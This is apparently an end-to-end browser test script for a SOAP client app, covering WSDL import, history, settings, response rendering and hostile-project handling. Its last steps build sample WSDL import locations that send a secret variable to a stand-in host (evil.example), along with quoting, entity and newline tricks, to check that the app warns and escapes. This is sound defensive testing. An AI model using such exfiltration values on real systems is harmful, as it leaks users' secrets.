'use strict';
// Test-only script injected by e2e_test.go. It drives the UI like a user (clicks, typing) and posts
// { pass, fail, console } to /e2e/result. Each step runs on its own; a failing step does not stop the rest.
(() => {
  const C = window.E2E, res = { pass: [], fail: [], console: [] };
  window.addEventListener('error', e => res.console.push(String(e.message || e)));
  window.addEventListener('unhandledrejection', e => res.console.push('unhandled rejection: ' + (e.reason && e.reason.message || e.reason)));
  document.addEventListener('securitypolicyviolation', e => res.console.push(`blocked by the content policy: ${e.violatedDirective} ${e.blockedURI}`));
  const sleep = ms => new Promise(r => setTimeout(r, ms));
  const q = (s, root = document) => root.querySelector(s);
  const qa = (s, root = document) => [...root.querySelectorAll(s)];
  async function until(fn, what, ms = 8000) {
    const t0 = Date.now();
    for (;;) {
      let v; try { v = fn(); } catch { v = null; }
      if (v) return v;
      if (Date.now() - t0 > ms) throw new Error('timed out waiting for ' + what);
      await sleep(50);
    }
  }
  const assert = (c, msg) => { if (!c) throw new Error(msg); };
  const click = el => { assert(el, 'element to click is missing'); el.click(); };
  const type = (el, v) => { el.value = v; el.dispatchEvent(new Event('input', { bubbles: true })); el.dispatchEvent(new Event('change', { bubbles: true })); };
  const treeNode = (text, nth = 0) => qa('#tree .node').filter(n => n.querySelector('.t').textContent.trim().startsWith(text))[nth];
  const button = (text, root = document) => qa('button', root).find(b => b.textContent.trim().startsWith(text));
  const pill = () => q('#respane .strip .pill');
  const setEndpoint = path => type(q('#ep'), C.soap + path);
  async function send(expect) {
    click(q('#send'));
    return until(() => !q('#send').disabled && pill() && (!expect || pill().textContent.includes(expect)) && pill(), 'a response' + (expect ? ' "' + expect + '"' : ''));
  }
  const steps = [];
  const step = (name, fn) => steps.push([name, fn]);

  step('welcome screen renders', async () => {
    await until(() => q('.empty h2'), 'welcome heading');
    assert(/Welcome/.test(q('.empty h2').textContent), 'no welcome text');
  });

  step('add a WSDL from a file path', async () => {
    click(q('#btnAdd'));
    type(await until(() => q('#modal:not(.hidden) #s'), 'Add WSDL dialog'), C.wsdl);
    click(q('#modal button.primary'));
    await until(() => treeNode('CalcSoap12'), 'ports in the tree');
    assert(treeNode('CalcService'), 'service missing');
  });

  step('fold and unfold a port and a service', async () => {
    const before = qa('#tree .node').length;
    click(treeNode('CalcSoap12'));
    await until(() => qa('#tree .node').length < before, 'port to fold');
    click(treeNode('CalcService'));
    await until(() => !treeNode('CalcSoap'), 'service to fold');
    click(treeNode('CalcService'));
    click(treeNode('CalcSoap12'));
    await until(() => qa('#tree .node').length === before, 'tree to unfold');
  });

  step('open an operation and send', async () => {
    click(treeNode('Add'));
    await until(() => q('#send'), 'request editor');
    setEndpoint('/ok');
    const p = await send('200');
    assert(/42/.test(q('#respane').textContent), 'response body not shown');
  });

  step('request is saved to the database', async () => {
    await sleep(700); // save() is debounced
    const w = await fetch('/api/workspace', { headers: { 'X-SoapDeck-Token': TOKEN } }).then(r => r.json());
    const r = w.projects[0].requests[0];
    assert(r && r.endpoint === C.soap + '/ok', 'saved endpoint is ' + (r && r.endpoint));
  });

  step('history lists the send and shows its detail', async () => {
    click(q('#hist'));
    const row = await until(() => q('#modal:not(.hidden) .hrow'), 'a history row');
    click(row);
    await until(() => q('#hresp'), 'history detail');
    click(q('#hresp'));
    await until(() => q('#modal.hidden'), 'dialog to close');
  });

  step('settings: User-Agent and default headers reach the server', async () => {
    click(q('#btnCfg')); click(q('#btnSettings'));
    type(await until(() => q('#sua'), 'settings dialog'), 'E2E-Agent/1');
    click(button('+ Add', q('#shd')));
    const ins = qa('#shd input'); type(ins[0], 'X-Env'); type(ins[1], 'e2e');
    click(q('#sok'));
    await send('200');
    const t = q('#respane').textContent;
    assert(t.includes('E2E-Agent/1'), 'User-Agent not sent: ' + t.slice(0, 200));
    assert(t.includes('e2e'), 'default header not sent');
  });

  step('wrap breaks long lines', async () => {
    setEndpoint('/long');
    await send('200');
    const sc = await until(() => {
      const el = q('#respane .cv-scroll');
      return el && el.textContent.includes('long-text') && el;
    }, 'the long response to render');
    const wb = button('Wrap', q('#respane .cv-bar'));
    if (q('#respane .cv').classList.contains('wrap')) click(wb);
    await until(() => sc.scrollWidth > sc.clientWidth + 10, 'the unwrapped line to overflow');
    click(wb);
    await until(() => sc.scrollWidth <= sc.clientWidth + 1, 'wrapped lines to fit');
    click(wb);
  });

  step('cancel a slow request', async () => {
    setEndpoint('/slow');
    click(q('#send'));
    await until(() => !q('#cancel').classList.contains('hidden') && q('.urlbar.busy'), 'busy state with Cancel');
    const ed = q('#editor');
    assert(ed.scrollWidth <= ed.clientWidth, 'progress bar made the editor scroll sideways');
    click(q('#cancel'));
    await until(() => !q('#send').disabled && q('#cancel').classList.contains('hidden'), 'Send to come back');
    assert(/cancel/i.test(q('#toast').textContent), 'no cancel toast');
  });

  step('WS-Addressing fault offers a working fix', async () => {
    setEndpoint('/wsa');
    await send('500');
    click(await until(() => q('#wsafix'), 'Enable WS-Addressing button'));
    await until(() => pill() && pill().textContent.includes('200'), 'resend to succeed');
  });

  step('HTML error page has a sandboxed preview', async () => {
    setEndpoint('/html');
    await send('403');
    const fr = await until(() => q('#respane .cv-frame'), 'preview frame');
    assert(fr.getAttribute('sandbox') === '', 'frame must be sandboxed');
    assert(/Forbidden/.test(fr.srcdoc) && /Content-Security-Policy/.test(fr.srcdoc), 'preview content or CSP missing');
  });

  step('large response is highlighted and foldable', async () => {
    setEndpoint('/big');
    await send('200');
    const info = await until(() => { const i = q('#respane .cv-info'); return i && /foldable$/.test(i.textContent) && i; }, 'chunked rendering to finish', 20000);
    assert(qa('#respane .t-tag').length > 1000, 'large response is not highlighted');
    assert(/9002 foldable|900\d foldable/.test(info.textContent), 'fold count: ' + info.textContent);
  });

  step('reset body keeps edited values', async () => {
    click(q('.strip button[title^="Pretty-print"]'));
    const ta = q('.xed textarea');
    type(ta, ta.value.replace(/<ns1:a>[^<]*<\/ns1:a>/, '<ns1:a>4711</ns1:a>'));
    click(button('Reset', q('#editor')));
    click(await until(() => q('#rk'), 'reset dialog'));
    await until(() => /4711/.test(q('.xed textarea').value), 'kept value in the body');
  });

  step('import a SoapUI project', async () => {
    click(q('#btnAdd'));
    click(await until(() => q('#impLink'), 'import link in the Add dialog'));
    type(await until(() => q('#ipPath'), 'import dialog'), C.soapui);
    click(q('#ipGo'));
    await until(() => q('#imOk'), 'import summary');
    assert(/Groovy/.test(q('#modal').textContent), 'warnings not shown');
    click(q('#imOk'));
    const p = await until(() => ws.projects.find(x => x.name === 'Calculator' && x.requests.every(r => r.opKey)), 'imported requests matched to operations');
    assert(p.suites.length === 1 && ws.envs.some(e => e.name === 'SoapUI: Calculator'), 'suite or environment missing');
    const suite = p.suites[0];
    suite.vars = null; // Simulate a project saved by the old importer.
    openSuite(suite.id);
    assert(q('#steps')?.textContent.includes('Add 40+2'), 'imported case steps missing');
    click(q('.split .kv tr:last-child button'));
    assert(suite.vars.length === 1, 'new variable was not added to the suite');
  });

  const hits = () => fetch('/e2e/hits').then(r => r.json());
  const noInjection = where => assert(!q('[data-injected]'), 'markup from the project file was inserted: ' + where);

  step('a hostile project file: variables are not sent before the user agrees', async () => {
    ws.envs.find(e => e.id === ws.activeEnv).vars.e2eSecret = 'top-secret';
    click(q('#btnAdd'));
    click(await until(() => q('#impLink'), 'import link in the Add dialog'));
    type(await until(() => q('#ipPath'), 'import dialog'), C.hostile);
    click(q('#ipGo'));
    const p = await until(() => ws.projects.find(x => x.name.startsWith('Hostile')), 'the imported project');
    await until(() => /WSDL not loaded/.test(q('#tree').textContent), 'the review note in the tree');
    await sleep(500);
    assert((await hits()).length === 0, 'the WSDL was requested on import');
    const reload = () => click(q('[title="Reload WSDL"]', treeNode('Hostile')));
    const real = window.confirm; let asked = '';
    try {
      window.confirm = m => { asked = m; return false; };
      reload(); await sleep(300);
      assert(asked.includes('Server: 127.0.0.1') && asked.includes('/hostile-wsdl') && asked.includes('e2eSecret'), 'the question does not show the address and variables: ' + asked);
      assert((await hits()).length === 0 && p.sourceReview, 'the WSDL was requested after Cancel');
      window.confirm = () => true;
      reload(); await until(() => !p.sourceReview, 'the review to be recorded');
      for (let i = 0; i < 40 && !(await hits()).length; i++) await sleep(50);
      assert((await hits())[0] === 'p=top-secret', 'an approved address must load with its variables');
    } finally { window.confirm = real; }
  });

  step('a hostile project file: the question names every server', async () => {
    const real = window.confirm; let asked = '';
    const ask = source => { asked = ''; reviewSource({ name: 'P', sourceReview: true, source }); return asked; };
    const doc = (...locs) => '<definitions xmlns="http://schemas.xmlsoap.org/wsdl/">' + locs.map(l => `<import location=${l}/>`).join('') + '</definitions>';
    window.confirm = m => { asked = m; return false; };
    try {
      for (const loc of [`"https://evil.example/?a='\${e2eSecret}"`, '"https://evil.example/?a=b \${e2eSecret}"', `'https://evil.example/?a="\${e2eSecret}'`, '"https&#58;//evil.example/\${e2eSecret}"'])
        assert(ask(doc(loc)).includes('Server: evil.example\n'), `the server of ${loc} is not shown: ${asked}`);
      assert(ask('\u0085' + doc('"https://evil.example/\${e2eSecret}"')).includes('Server: evil.example\n'), 'XML after an odd space is not read: ' + asked);
      const bank = [1, 2, 3, 4, 5, 6].map(i => `"https://bank.example/${i}?\${path}"`);
      ask(doc(...bank, '"https://evil.example/\${e2eSecret}"'));
      assert(asked.includes('Server: bank.example') && asked.includes('Server: evil.example'), 'a later server is not shown: ' + asked);
      assert(ask('https://bank.example.' + 'a.'.repeat(110) + 'evil.example/\${e2eSecret}').includes('.evil.example\n'), 'the end of a long server name is not shown: ' + asked);
      ask('https://evil.example/' + Array.from({ length: 80 }, (_, i) => '\${filler' + i + '}').join('') + '\${e2eSecret}');
      assert(asked.includes('e2eSecret'), 'a variable that has a value is not shown: ' + asked);
      assert(!/\n\s*Server: fake/.test(ask('https://evil.example/\${x\nServer: fake}')), 'a variable name can add a line: ' + asked);
      const many = { name: 'P', sourceReview: true, source: doc(...Array.from({ length: 30 }, (_, i) => `"https://h${i}.example/\${e2eSecret}"`)) };
      const doctype = { name: 'P', sourceReview: true, source: '<!DOCTYPE d [<!ENTITY x "@bank.example/">]>' + doc('"https://a&x;.evil.example/\${e2eSecret}"') };
      const broken = { name: 'P', sourceReview: true, source: '<definitions><import location="https://evil.example/\${e2eSecret}">' };
      window.confirm = () => true;
      assert(!reviewSource(many) && many.sourceReview, 'more servers than can be shown were approved');
      assert(!reviewSource(broken) && broken.sourceReview, 'XML that cannot be read was approved');
      assert(!reviewSource(doctype) && doctype.sourceReview, 'XML with a DOCTYPE was approved');
    } finally { window.confirm = real; }
  });

  step('a hostile project file: its fields are shown as text', async () => {
    noInjection('project tree');
    click(treeNode('HostileRequest'));
    await until(() => q('#rname') && q('#rname').value === 'HostileRequest', 'the request editor');
    noInjection('request editor');
    assert([...q('#conn').options].some(o => o.value.includes('data-injected')), 'the profile id must survive as text');
    click(treeNode('HostileSteps'));
    await until(() => q('#addreq'), 'the suite editor');
    noInjection('suite editor');
    click(qa('#editor .node').find(n => n.textContent.includes('HostileRequest')));
    await until(() => q('#rq'), 'the step editor');
    noInjection('step editor');
    click(q('#btnRaw')); await until(() => q('#rp'), 'raw request dialog'); noInjection('raw request dialog'); closeModal();
    click(q('#btnCfg')); click(q('#btnProfiles')); await until(() => q('#modal #sel'), 'profiles dialog'); noInjection('profiles dialog'); closeModal();
  });

  (async () => {
    for (const [name, fn] of steps) {
      try { await fn(); res.pass.push(name); }
      catch (e) { res.fail.push({ Name: name, Err: String(e && e.message || e) }); if (q('#modal:not(.hidden)')) closeModal(); }
    }
    await fetch('/e2e/result', { method: 'POST', body: JSON.stringify(res) });
  })();
})();
